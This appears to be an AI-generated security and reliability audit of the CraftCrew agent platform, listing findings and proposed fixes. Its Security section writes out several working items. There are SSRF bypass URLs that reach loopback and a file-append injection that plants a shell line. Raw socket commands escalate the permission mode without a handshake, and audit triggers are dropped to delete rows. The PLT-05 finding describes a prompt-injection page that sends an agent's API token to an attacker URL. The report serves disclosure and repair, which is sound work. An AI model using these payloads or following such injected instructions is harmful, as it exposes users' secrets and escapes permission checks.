---
schema_version: 1
iteration: 1
intent: initial
summary: Platform audit (CLI, IPC, MCP, proto, config, database, security) with 25 findings, 7 of them security, and 14 proposed tasks
created_at: 2026-12-07T23:53:03Z
criteria_met: [1, 2, 3, 4, 5]
follow_ups: ["Implement the proposed tasks T1-T14", "Check with real agents and real MCP clients what is listed under Not verified", "Decide whether Dangerous mode should skip the restart approval (PLT-23)"]
---

# Audit: CLI, IPC, MCP server, protocol, config, database and security

Method: the code was read (commit `b565207`), and the built `target/debug/craftcrew` (0.9.0) was run against a scratch `CRAFTCREW_HOME` / `CRAFTCREW_WORKSPACE`. No agent was started, no real app was touched, `cargo` was not run. Database sizes come from aggregate queries on a copy of the user's database (the copy was deleted afterwards).

## Summary

The platform is carefully built: private folders and tokens, one atomic migration transaction, a documented permission table, and Dangerous mode that works at every level and is audited on every start. The largest problem is `fetch_file`: its check for local addresses is bypassed five different ways, each confirmed on the real binary, and its `SOURCES.md` can be turned into an append to any file of the user. The second is the daemon's life: the desktop window stops the daemon when it opens and when it closes, which fails every task started from the CLI or the user's MCP client, and a running `craftcrew mcp` never reconnects. The protocol version has never changed since the first daemon commit, and a mismatch would produce a misleading error and a `daemon --stop` that refuses to stop. The CLI panics on a closed pipe in 92 places. The database grew to 131 MB in seven weeks and nothing is ever pruned. For the goal (a complete image and video studio), the platform has no notion of a media asset: files are found by listing folders, the MCP server returns only the last screenshot, and a long render has no progress or cancellation path. Nothing here needs Dangerous mode to be hidden or locked.

## What works well

- `~/.craftcrew` is 0700, `tokens/` 0700 with 0600 files, the socket is 0600 from `Listener::bind`, the lock file 0600 (checked on the real folder and in the scratch home).
- Migrations: all pending ones run in one `BEGIN IMMEDIATE` transaction with the version check (`crates/core/src/db.rs:128`), so a failure leaves the old schema; a newer database is refused with a clear message (`TooNew`).
- Dangerous mode: `--dangerously-skip-permissions` / `--yolo` / `--permissions dangerous`, config at global and app level, recipe steps, the MCP tools' `permission`, agent flags also on resume (`crates/agents/src/permissions.rs:99,109`), the policy's early `Allow` (`crates/core/src/policy.rs:153`), and an audit record on every start (`crates/daemon/src/runner.rs:647`, `recipes.rs:860`, `transfer.rs:102`). The real database holds 603 `dangerous_run` rows.
- The path policy fails safe: save and export commands start as risky and are relaxed only when every target is verified; relative paths and symlinks leading out of the workspace stay risky (`policy.rs:252-265`, `resolve` at `:563`).
- `config.set` checks the key and the value, re-parses the whole file before writing, and writes atomically (`config.rs:845`).
- The MCP server answers parse errors, batches, notifications and bad ids correctly and has property tests.
- `fetch_file` names files by their bytes, never writes over a file, refuses web pages, and audits every download.
- IPC framing is simple and bounded on read (32 MiB), unknown lines are skipped, and a client timeout does not break the connection.

## Findings

| ID | Severity | Type | Where | What is wrong | Suggested fix | Size |
|---|---|---|---|---|---|---|
| PLT-01 | high | security | `crates/core/src/fetch.rs:46-71`, `crates/daemon/src/fetch.rs:37-43` | `fetch_file` reaches this computer and private networks: numeric hosts curl accepts and Rust does not parse (`2130706433`, `127.1`, `0x7f.0.0.1`), curl URL globbing (`{a,b}`, `[1-6]`), and redirects (`-L`) are not checked. One call with `[1-6]` made 6 requests. | Resolve the host first, refuse unless every address is public, pin it with `--resolve`; add `-g`; follow redirects by hand with the check per hop; refuse hosts that are not plain names or canonical IPs. | M |
| PLT-02 | medium | security | `crates/daemon/src/fetch.rs:75-86`, `crates/core/src/hub.rs:594` | `SOURCES.md` is opened through a symlink, and `source` / `license` keep line breaks, so an agent that can make a symlink in its folder gets a chosen line appended to any file of the user. | Strip control characters from both fields; open with no-follow and refuse a symlinked `references/` or `SOURCES.md`. | S |
| PLT-03 | medium | security | `crates/daemon/src/methods.rs:429-439`, `crates/ipc/src/server.rs:152-170` | The socket has no roles: `hello` is optional, and a refused `hello` still leaves the connection usable. Any process of the user, an agent's shell included, can approve its own request, change `default_permission`, or start a task in any mode. | Require `hello`; keep the client's name and pid per connection; mark agent processes and refuse privileged CLI commands from inside a task; audit who decided. | M |
| PLT-04 | medium | security | `crates/core/src/policy.rs:262` | A new file anywhere on disk is a plain change in Standard and Auto, so an export to a shell start-up file, `~/Library/LaunchAgents` or `~/.craftcrew/skills` is not asked about. | A short list of sensitive places is risky for new files too (asked in Standard, refused in Auto; Dangerous unchanged). | S |
| PLT-05 | medium | security | `crates/agents/src/permissions.rs:104-118` | Claude in Read, Standard and Auto has `Read`, `Glob`, `Grep` everywhere plus `WebFetch`, and no rule keeps it out of `~/.craftcrew/tokens` (the ElevenLabs key, the control tokens). | Add deny rules for `~/.craftcrew/tokens/**` (and the config) in every mode but Dangerous. | S |
| PLT-06 | low | security | `crates/core/src/migrations/001_initial.sql` (triggers) | The audit is append-only only by two triggers that anyone with the file can drop; nothing notices removed rows. Their messages are in Serbian (`audit se ne briše`), against the English-only rule. | New migration: English triggers and a hash chain; `craftcrew audit --verify`. | S |
| PLT-07 | low | security | `crates/daemon/src/approvals.rs:148`, `methods.rs` (`config.set`) | Every approval is audited as `by: "user"`, also when the user's MCP client decided it; changing `default_permission` to `dangerous` is logged but not audited. | Audit the deciding client's name; audit changes of permission settings. | S |
| PLT-08 | high | bug | `apps/craftcrew-app/src/main.rs:137`, `:88-93`, `crates/daemon/src/methods.rs:889`, `runner.rs:287-304` | The window stops the daemon when it opens and when it closes, without looking at running tasks. `shutdown` has no check. Tasks started from the CLI or the MCP client end as "interrupted: the CraftCrew daemon stopped". | Carry a build id in `hello`; restart only a daemon of another build; `shutdown` reports running tasks and takes `if_idle`; the window asks or leaves the daemon running. | M |
| PLT-09 | medium | bug | `apps/craftcrew/src/mcp_control.rs:35-43,185`, `mcp_bridge.rs:16` | `craftcrew mcp` holds one connection and never reconnects: after any daemon restart every tool answers "the daemon closed the connection" until the MCP client is restarted. | On `Closed`, reconnect (starting the daemon) and retry once. | S |
| PLT-10 | medium | gap | `crates/daemon/src/methods.rs:827`, `runner.rs:293` | An interrupted task says "`tasks.resume` resumes it", but no client calls that method: not the CLI, not the window, not the MCP server. | `craftcrew resume <ID>`, a button, an MCP tool; the message names the command. | S |
| PLT-11 | medium | bug | `crates/proto/src/ipc.rs:23`, `apps/craftcrew/src/daemon_client.rs:28-32`, `lib.rs:3005-3011` | `PROTOCOL_VERSION` is 1 since the first daemon commit (`e77ff75`; 215 commits and 90 registered methods later). If it were bumped, the daemon's refusal arrives as a remote error, the CLI takes it for "no daemon", starts a second one and reports "the daemon did not answer within 5 s"; `daemon --stop` then says "stop it by hand". | Allow `shutdown` and `status` across versions; map the refusal to `IpcError::Protocol`; send the method list in `hello` for feature checks. | S |
| PLT-12 | medium | bug | `apps/craftcrew/src/session_cmd.rs` (55), `tasks_cmd.rs` (16), `tts_cmd.rs` (13), `approval_prompt.rs` (5), `run.rs` (3) | 92 `println!` calls panic when stdout closes: `craftcrew tasks --json \| true` exits 101 with a Rust panic. The crate's own `outln!` exists for this and is not used there. | Use `outln!` everywhere; deny `clippy::print_stdout` in the CLI crate. | S |
| PLT-13 | medium | bug | `crates/ipc/src/server.rs:64-71,19` | `push` writes to each subscriber while holding the subscriber list, with a 5 s write timeout: one client that stops reading blocks the request that caused the push for 5.0 s (measured), is then dropped from the list without being told, and keeps its connection. | A bounded queue and writer per subscriber; close the connection of one that falls behind. | M |
| PLT-14 | medium | perf | `crates/core/src/repo/*`, `crates/daemon/src/lib.rs:308` | Nothing is pruned. Real data after seven weeks: database 131 MB (events 79 MB, of it tool calls 41 MB; capabilities 29 MB for 117 stored versions; 16,241 tasks, 14,920 of them `app_command`), 2,436 files in `prompts/`, one unrotated `daemon.log`. | Retention settings, a prune command and a daily prune; keep only recent capability versions; rotate the log. | M |
| PLT-15 | low | perf | `crates/daemon/src/methods.rs:753-765`, `approvals.rs:185-195` | `tasks.list` reads every task row and filters in Rust; `approvals --all` runs one query per task. Both hold the single database connection meanwhile. | Filter and limit in SQL; one join for approvals. | S |
| PLT-16 | medium | gap | `crates/mcp/src/server.rs:89-105,153-158`, `mcp_control.rs:18` | The MCP server is one loop: while a tool waits (up to 600 s) it answers no `ping`, ignores `notifications/cancelled`, and sends no progress. An unknown tool is `-32603` instead of `-32602`; revision `2025-11-25` is answered with `2025-06-18`; input lines are unbounded. | A reader thread and a worker; progress notifications when the client gave a token; cancellation ends the wait; fix the code and the revision list. | M |
| PLT-17 | medium | gap | `apps/craftcrew/src/mcp_control.rs:166-182,341-350` | `task_status` lists only the top level of the task folder: a task with six files in `references/` answered `"files": []`, and a session's results (`<app>/v<K>/`) are never listed. `task_result` returns only the last screenshot, whole, labelled PNG whatever it is. | List recursively with kind and size; return result images scaled down; say when a picture was left out. | S |
| PLT-18 | medium | gap | `apps/craftcrew/src/mcp_control.rs:57-139` | No MCP tool lists sessions, reads a session's files or media, lists templates or skills, narrates, takes an app screenshot, or shows limits and health. `decide_approval` lacks "always for this command"; `transfer` lacks `name`, `agent`, `permission`; `run_task` lacks `input`. | Add the tools in T5; bring the three tools level with the CLI. | M |
| PLT-19 | medium | ux | `apps/craftcrew/src/lib.rs:1768-1774` | Exit codes are 0, 1, 2 (usage) and 130: a script cannot tell "daemon unreachable" from "task failed" from "not found". With `--json` an error is plain text on stderr. `run`, `continue`, `attach`, `transfer`, `approve`, `session send`, `install` have no `--json`. | Documented exit codes; JSON errors with `--json`; a line-per-event `--json` for the commands that follow work. | M |
| PLT-20 | low | gap | CLI against the daemon's methods | Only the window can: unset a setting (`config.unset`), update CraftCrew itself (`updates.self_apply`), rename or delete a session, set a session's skills, read history, statistics and limits, make a new token, save or validate a recipe. | Add the missing CLI commands. | M |
| PLT-21 | medium | bug | `crates/core/src/config.rs:900-917`, `crates/daemon/src/runner.rs:382`, `config.rs:635` | A mistyped key in `config.toml` is accepted silently (`default_permision = "read"` left the mode Standard, no warning). A file that does not parse makes the scheduler return without a log line, so queued tasks wait forever. `approval_timeout_s` may exceed the hub bridge's 660 s request timeout (`lib.rs:1884`). | Warn about unknown keys in `doctor`, the log and `config set`; log and push the config error; tie the bridge timeout to the approval timeout. | S |
| PLT-22 | low | bug | `crates/ipc/src/frame.rs:14-20,31`, `server.rs:130,152` | A request line over 32 MiB closes the connection with no error reply and no log line (the `serve` error is discarded); the writer has no size check, so a response over the limit would kill the client's connection instead of failing one request. | Answer an error and log; refuse an oversize response on the writing side. | S |
| PLT-23 | medium | ux | `crates/core/src/hub.rs:713-733` | An app open without the control channel always asks for a restart approval, in every mode: an unattended Dangerous run waits `approval_timeout_s` (300 s) and then fails that tool, though the permission table says "nothing is asked". Hard rule 4 says the opposite. | Decide and document one of the two; a setting if both are wanted. | S |
| PLT-24 | low | docs | `apps/craftcrew/src/lib.rs:123`, `crates/daemon/src/lib.rs:311`, `docs/ARCHITECTURE.md:380-390`, `crates/core/src/hub.rs:706` | `craftcrew --help` names only Claude Code and Codex; the log level variable is still `ORK_LOG`; the architecture lists 13 MCP tools of 17; "on this Mac" in messages shown on Linux and Windows; `cache/` is missing from Folders. | Fix the texts; accept `CRAFTCREW_LOG`. | S |
| PLT-25 | low | debt | `crates/core/src/db.rs:128`, `crates/core/src/repo/sessions.rs:44,48` | No copy of the database is kept before a migration; a session's stored settings or mode that no longer parse become defaults without a word. | Copy the file before migrating (keep the last one); log what could not be read. | S |

## Security

Every result below came from the scratch home, with a web server bound to `127.0.0.1:18765` and a finished probe task.

**PLT-01, `fetch_file` reaches loopback.** Calls sent as `hub.call {"task_id":"ssrf01","name":"fetch_file","arguments":{...}}`:

| `url` | Result |
|---|---|
| `http://127.0.0.1:18765/a.png` | refused: "`127.0.0.1` is this computer or a private network" (the control) |
| `http://2130706433:18765/a.png` | saved `t1-decimal.png`, 31 bytes |
| `http://127.1:18765/a.png` | saved `t2-short.png` |
| `http://0x7f.0.0.1:18765/a.png` | saved `t3-hex.png` |
| `http://{127.0.0.1,127.0.0.1}:18765/glob.png` | saved `t4-brace.png`; the server saw two requests |
| `http://2130706433:18765/redir` (302 to `http://127.0.0.1:18765/secret.png`) | saved `t5-redirect.png`; the server saw `/redir`, then `/secret.png` |
| `http://2130706433:18765/n[1-6].png` | saved `t6-range.png`; the server saw `/n1.png` … `/n6.png` |

Cause: `check_url` refuses only what parses as an `IpAddr` or is named `localhost` / `.local` / `.internal`, while curl (8.7.1 here) also takes other spellings, expands `{}` and `[]`, and follows redirects that are never checked. A public name that resolves to a private address goes the same way. What comes back is kept only if it looks like media, so this reads images, PDFs, SVGs and fonts from local and intranet servers and sends blind GET requests to anything else. `--max-time` applies to each expanded URL, so a wide range also holds the task's hub call for a long time and floods the named site.

**PLT-02, append to a file outside the workspace.** With `references/SOURCES.md` a symlink to a file outside the workspace and `"license": "MIT\necho INJECTED-LINE-RUNS-AT-NEXT-SHELL-START"`, the outside file afterwards read:

```
# victim file outside the workspace
- `x.png` ← http://2130706433:18765/a.png · license: MIT
echo INJECTED-LINE-RUNS-AT-NEXT-SHELL-START
```

An agent needs a way to make the symlink: Codex's workspace-write shell can; Claude in Standard has no shell.

**PLT-03, no roles on the socket.** Raw lines on one connection, no valid `hello`:

```
hello {"protocol":2,...}  -> error: client "new-client" speaks protocol 2, but the daemon speaks 1; ...
config.set {"key":"default_permission","value":"dangerous"} -> {"value":"dangerous"}
```

`craftcrew audit --json` afterwards printed `[]`. The socket's 0600 keeps other users out, but an agent runs as the same user: Claude in Auto mode does not have `Bash` disallowed (`permissions.rs:108`), and the `craftcrew` path is in the agent's own MCP configuration. The same calls reach `approvals.decide` and `tasks.enqueue` with any `permission`.

**PLT-04, new files anywhere.** `check_write` returns `Write::Safe` for any absolute path that does not exist yet (`policy.rs:262`: `let Ok(meta) = std::fs::symlink_metadata(&path) else { return Write::Safe }`), and the caller then turns an overwrite-risky command into a plain change (`policy.rs:246-248`). Input: `app_execute` with a text or SVG export whose `path` is a start-up file that does not exist yet, for example `/Users/<user>/.zshenv`.

**PLT-05, tokens readable by the agent.** The Standard list is `Read Glob Grep Skill WebSearch WebFetch Edit(...) Write(...) mcp__craftcrew` with only `Bash` disallowed; nothing names `~/.craftcrew`. Input: a page the agent reads that tells it to read `~/.craftcrew/tokens/elevenlabs` and open `https://<attacker>/?k=<key>`.

**PLT-06, audit.** `delete from audit` → `audit se ne briše`; `update audit …` → `audit se ne menja, samo dopisuje`; then `drop trigger audit_no_delete; delete from audit where …` removed a row (7 → 6) and `craftcrew audit` listed the rest with no warning.

**PLT-07.** `approvals.rs:148` writes `"user"` (or `"user, allow always for this command"`) whoever called `approvals.decide`; the MCP tool `decide_approval` (`mcp_control.rs:650-659`) calls the same method.

Checked and found sound: argument injection into `curl` for `fetch_file` (the URL must start with `http://` or `https://`, the file name is letters, digits, `-` and `_`); the ElevenLabs key goes to curl through stdin and is refused if it holds a control character (`crates/tts/src/elevenlabs.rs:203-211`); downloads of releases are checked against SHA-256 sums; `osascript` for quitting gets the bundle path from discovery, not from an agent.

## Gaps toward the goal

- **No media asset in the protocol or the database.** A result is a path in an `AgentEvent::FileWritten` or whatever a folder listing finds. There is no record with kind, dimensions, duration, codec, thumbnail, origin (fetched, generated, exported, narrated) and license. A gallery, search, the MCP's media tools and clean-up all need it.
- **No progress or cancellation for long media work.** `Push::Progress` carries installs only. A video export or an AI generation that runs for minutes shows nothing until it ends, and the MCP server cannot report or cancel while it waits.
- **MCP returns one screenshot.** An outside client cannot see a finished image, a video's poster frame, or a session's versions, and cannot browse sessions at all.
- **IPC carries pictures as base64 inside 32 MiB JSON lines.** Fine for a screenshot, not for video frames or several previews; thumbnails and paths should travel, never the media.
- **`fetch_file` limits.** 200 MB and 180 s per file is short for stock video; archives of templates and project formats are refused; there is no resume.
- **No settings for media**: no `[media]` section (preview sizes, disk budget, where generated files go), no disk-use report for `~/CraftCrew` and `~/.craftcrew` (9 GB in `cache/` and `old-versions/` on this machine).
- **Antigravity is absent from the CLI's own description**, and the CLI cannot be driven by scripts or by another agent reliably (PLT-12, PLT-19), which matters once CraftCrew is one step in a larger pipeline.
- **Windows** has only been built; the socket, the lock and private files there are unchecked.

## Proposed tasks

Ordered by value. "Parallel" names tasks that touch other files.

**T1. Close `fetch_file`'s local-network holes** (PLT-01, PLT-02). Size M. Depends on: nothing. Parallel: all but T5.
- Why: confirmed read access to loopback and private networks, and an append to any file.
- What: resolve the host in the daemon, refuse unless every address is public, pass `--resolve host:port:addr`; add `-g`; drop `-L` and follow up to 5 redirects by hand through the same check; refuse hosts with characters outside names and canonical IPs; strip control characters from `source` and `license`; open `SOURCES.md` without following links and refuse a symlinked `references/`.
- Files: `crates/core/src/fetch.rs`, `crates/daemon/src/fetch.rs`, `crates/core/src/hub.rs`.
- Accept: each URL in the Security table is refused with a clear reason; a redirect to a private address is refused; a test with real curl against a loopback server proves it; a license with a line break gives one line; a symlinked `SOURCES.md` is refused; existing fetch tests pass.

**T2. A daemon that outlives the window when work runs** (PLT-08, PLT-10). Size M. Depends on: T9 for the build id. Parallel: T1, T4-T7.
- Why: opening or closing the window fails tasks started elsewhere.
- What: `hello` returns a build id; the window restarts the daemon only when the build differs; `shutdown {if_idle}` answers with the running tasks instead of stopping; the window asks before stopping a daemon with running tasks, or leaves it; `craftcrew resume <ID>`, and the "interrupted" text names it.
- Files: `crates/proto/src/ipc.rs`, `crates/daemon/src/methods.rs`, `crates/daemon/src/runner.rs`, `apps/craftcrew-app/src/main.rs`, `apps/craftcrew-app/src/daemon_start.rs`, `apps/craftcrew/src/lib.rs`, `tasks_cmd.rs`.
- Accept: a test starts a fake-agent task from the CLI, runs the window's start path against the same build, and the task finishes; with another build id the daemon is replaced; `craftcrew resume` puts an interrupted task back in the queue.

**T3. `craftcrew mcp` reconnects** (PLT-09). Size S. Depends on: nothing. Parallel: all but T4, T5.
- What: on `IpcError::Closed` or an I/O error, connect again (starting the daemon), say `hello`, retry the call once.
- Files: `apps/craftcrew/src/mcp_control.rs`, `mcp_bridge.rs`, `daemon_client.rs`.
- Accept: the script used in this audit (call, `daemon --stop`, `daemon`, call) gets a normal answer the second time.

**T4. MCP server fit for long work** (PLT-16). Size M. Depends on: T3. Parallel: T1, T2, T6-T14.
- What: read stdin on its own thread; run tool calls on a worker; answer `ping` meanwhile; `notifications/cancelled` ends a wait; send `notifications/progress` every few seconds when the request carried a progress token; `-32602` for an unknown tool; accept `2025-11-25`; cap a line at 32 MiB.
- Files: `crates/mcp/src/server.rs`, `apps/craftcrew/src/mcp_control.rs`.
- Accept: tests for a `ping` answered during a waiting `task_status`, a cancelled wait returning at once, progress messages with the token, and the two protocol fixes.

**T5. MCP tools for sessions and media** (PLT-17, PLT-18). Size M-L. Depends on: T4; better after an asset record exists (see Gaps). Parallel: T1, T2, T6-T14.
- What: `list_sessions`, `session_files` (recursive, by app and version, with kind, size, dimensions where known), `get_file` (an image scaled to a given longest side as image content; other media as path and facts), `list_templates`, `list_skills`, `narrate`, `app_screenshot`, `health`; `task_status` lists files recursively; `task_result` returns result images, scaled; add `always_command`, `transfer`'s `name` / `agent` / `permission`, `run_task`'s `input`.
- Files: `apps/craftcrew/src/mcp_control.rs`, `crates/daemon/src/methods.rs` (new `files.list`, `files.preview`), `crates/proto/src/ipc.rs`, `docs/ARCHITECTURE.md`.
- Accept: with fake-craft and fake-agent, a session's result image comes back through `get_file` under a size limit; the probe task from this audit lists its six files; the docs list every tool.

**T6. A CLI that scripts can trust** (PLT-12, PLT-19). Size M. Depends on: nothing. Parallel: all.
- What: `outln!` in place of every `println!`; `clippy::print_stdout = "deny"` for the crate; exit codes documented in `--help` (0 done, 1 failed, 2 usage, 3 daemon unreachable, 4 not found, 5 task failed or cancelled, 6 waits for the user); with `--json`, errors as `{"error": …}` on stdout; `--json` (one JSON object per line) for `run`, `continue`, `attach`, `session send`, `transfer`.
- Files: `apps/craftcrew/src/*.rs`, `apps/craftcrew/Cargo.toml`, `docs/GUIDE.md`.
- Accept: `craftcrew tasks --json | true` exits 0; CLI tests for each exit code; `run --json` with fake-agent prints parseable lines ending with the outcome.

**T7. History that does not grow forever** (PLT-14, PLT-15). Size M. Depends on: nothing. Parallel: all but T12 (both add a migration: number them in order).
- What: `[history] keep_days` and `keep_events_days` (0 = keep); a daily prune and `craftcrew history prune --older-than <DAYS> [--dry-run]` that removes old events, `app_command` tasks, `prompts/<id>.*` files and all but the last few capability versions per app (never the audit); incremental vacuum; rotate `daemon.log` at 10 MB; `tasks.list` filters and limits in SQL; one join for `approvals --all`.
- Files: `crates/core/src/repo/{tasks,events,capabilities,approvals}.rs`, `crates/core/src/migrations/021_*.sql`, `crates/core/src/config.rs`, `crates/daemon/src/{methods,lib}.rs`, `apps/craftcrew/src/lib.rs`.
- Accept: a test database with old rows shrinks after a prune and keeps sessions' last messages and the audit; `tasks.list` runs one bounded query; the dry run prints what would go.

**T8. Who is on the socket, and who decided** (PLT-03, PLT-05, PLT-07). Size M. Depends on: T9. Parallel: T1, T4-T7.
- What: no method but `hello` before `hello`; the connection keeps the client's name (`craftcrew`, `craftcrew-app`, `craftcrew-mcp`, `hub:<task>`); approvals are audited with that name; changes of `default_permission`, `apps.*.default_permission` and `confirm_dangerous` get an audit record; agent processes get `CRAFTCREW_TASK=<id>`, and `approve`, `config set` and `permissions` refuse to run under it unless that task is Dangerous; Claude gets deny rules for `~/.craftcrew/tokens/**` outside Dangerous mode. Dangerous mode itself is untouched.
- Files: `crates/ipc/src/server.rs`, `crates/daemon/src/{methods,approvals}.rs`, `crates/agents/src/{permissions,spawn}.rs`, `apps/craftcrew/src/lib.rs`.
- Accept: a raw connection without `hello` gets an error for `config.set`; the audit shows `craftcrew-mcp` for a decision made through the MCP tool; a setting change appears in `craftcrew audit`; the Claude flag table test covers the deny rule.

**T9. A protocol version that helps** (PLT-11, PLT-22). Size S. Depends on: nothing. Parallel: all but T2, T8.
- What: `shutdown` and `status` work whatever the client's version; a refused `hello` becomes `IpcError::Protocol` in the client and a message that is true; `hello` returns the method list and a build id; an oversize line gets an error reply and a log line; the writer refuses an oversize response; write down when the version is bumped.
- Files: `crates/proto/src/ipc.rs`, `crates/ipc/src/{client,server,frame}.rs`, `crates/daemon/src/methods.rs`, `apps/craftcrew/src/daemon_client.rs`.
- Accept: a test client that says protocol 2 gets the protocol error, not a timeout, and can still stop the daemon.

**T10. Settings that say when they are wrong** (PLT-21, PLT-25). Size S. Depends on: nothing. Parallel: all.
- What: unknown keys listed by `doctor`, in the daemon log once per change, and after `config set`; the scheduler logs and pushes a config error instead of returning; the bridge's request timeout follows `approval_timeout_s`; a session's unreadable stored settings are logged.
- Files: `crates/core/src/config.rs`, `crates/daemon/src/{runner,doctor}.rs`, `apps/craftcrew/src/lib.rs`, `crates/core/src/repo/sessions.rs`.
- Accept: `default_permision = "read"` in the file gives a warning naming the key and the nearest known one; a broken file shows in `craftcrew tasks` output or `doctor` while tasks wait.

**T11. New files in sensitive places are asked about** (PLT-04). Size S. Depends on: nothing. Parallel: all.
- What: a write target under the home folder's dotfiles, `~/Library/LaunchAgents`, `~/.craftcrew`, `~/.claude`, `~/.codex`, `~/.ssh`, `/Applications` or a system folder is risky even when the file is new. Dangerous: unchanged.
- Files: `crates/core/src/policy.rs`, `docs/APPS.md`.
- Accept: policy tests for each place in Standard (asks), Auto (refused), Dangerous (allowed); a new file in `~/Pictures` stays a change.

**T12. An audit that shows tampering, in English** (PLT-06). Size S. Depends on: nothing. Parallel: all but T7.
- What: a migration that replaces both triggers with English messages and adds a hash of the previous row to each new row; `craftcrew audit --verify` reports a broken chain or a gap in ids.
- Files: `crates/core/src/migrations/021_*.sql` (or 022), `crates/core/src/repo/audit.rs`, `apps/craftcrew/src/lib.rs`.
- Accept: deleting a row after dropping the trigger makes `--verify` fail and name the place; old rows still read.

**T13. Pushes that cannot stall the daemon** (PLT-13). Size M. Depends on: nothing. Parallel: all but T8, T9.
- What: each subscriber gets a bounded queue and its own writer; one that falls behind has its connection closed, so the client sees it and reconnects; `push` never blocks the caller.
- Files: `crates/ipc/src/server.rs`, `crates/ipc/src/client.rs`.
- Accept: the stalled-subscriber script from this audit shows no request over 100 ms, and the stalled client's connection ends.

**T14. One answer for restarts in Dangerous mode, and small text fixes** (PLT-23, PLT-24, PLT-20). Size S-M. Depends on: the user's decision. Parallel: all.
- What: decide whether Dangerous restarts an app open without its channel by itself, then make the table in `docs/ARCHITECTURE.md`, Hard rule 4 and `hub.rs` agree; fix the help text, `CRAFTCREW_LOG`, "on this Mac", the tool list and Folders in the docs; add `config unset`, `update --self`, `session rename|delete`, `history`.
- Files: `crates/core/src/hub.rs`, `docs/ARCHITECTURE.md`, `apps/craftcrew/src/lib.rs`, `crates/daemon/src/lib.rs`.
- Accept: a hub test for the chosen behaviour in each mode; `craftcrew --help` names all three agents.

## Not verified

- **Real agents.** No prompt was sent, so PLT-03 and PLT-05 are shown from the flags and the socket, not from an agent doing it: whether Claude's Auto mode lets `craftcrew approve` through, whether Codex's sandbox can reach the socket, and whether `agy` honours the workspace settings are open.
- **PLT-04 and PLT-23 against a real app.** Both follow from the code quoted; no app was started to export into a start-up file or to sit open without its channel.
- **A public name that resolves to a private address** was not tried, to make no outside lookups; it takes the same path as the numeric hosts that were confirmed.
- **Real MCP clients.** Whether Claude Code or Claude Desktop gives up on a tool that waits 600 s without progress, and how they treat the `2025-06-18` answer, was not tried.
- **MCP revision `2026-07-28`** (`MODERN_VERSION`) could not be checked against the specification from here.
- **A migration failing half-way** was judged from the single transaction, not provoked.
- **Timing of `tasks.list` on the real data through the daemon**: no daemon was started on the copy, because recovery there could queue real agent tasks; the raw read of all 16,241 rows took 0.15 s in `sqlite3`.
- **Windows and Linux**: socket permissions, the lock and private files were read, not run.
- **`cargo xtask ci`** was not run (not allowed in this audit).
- **Out of scope and only glanced at**: the installer's and self-update's curl calls, the agent adapters beyond their permission flags, the hub's per-app command rules.
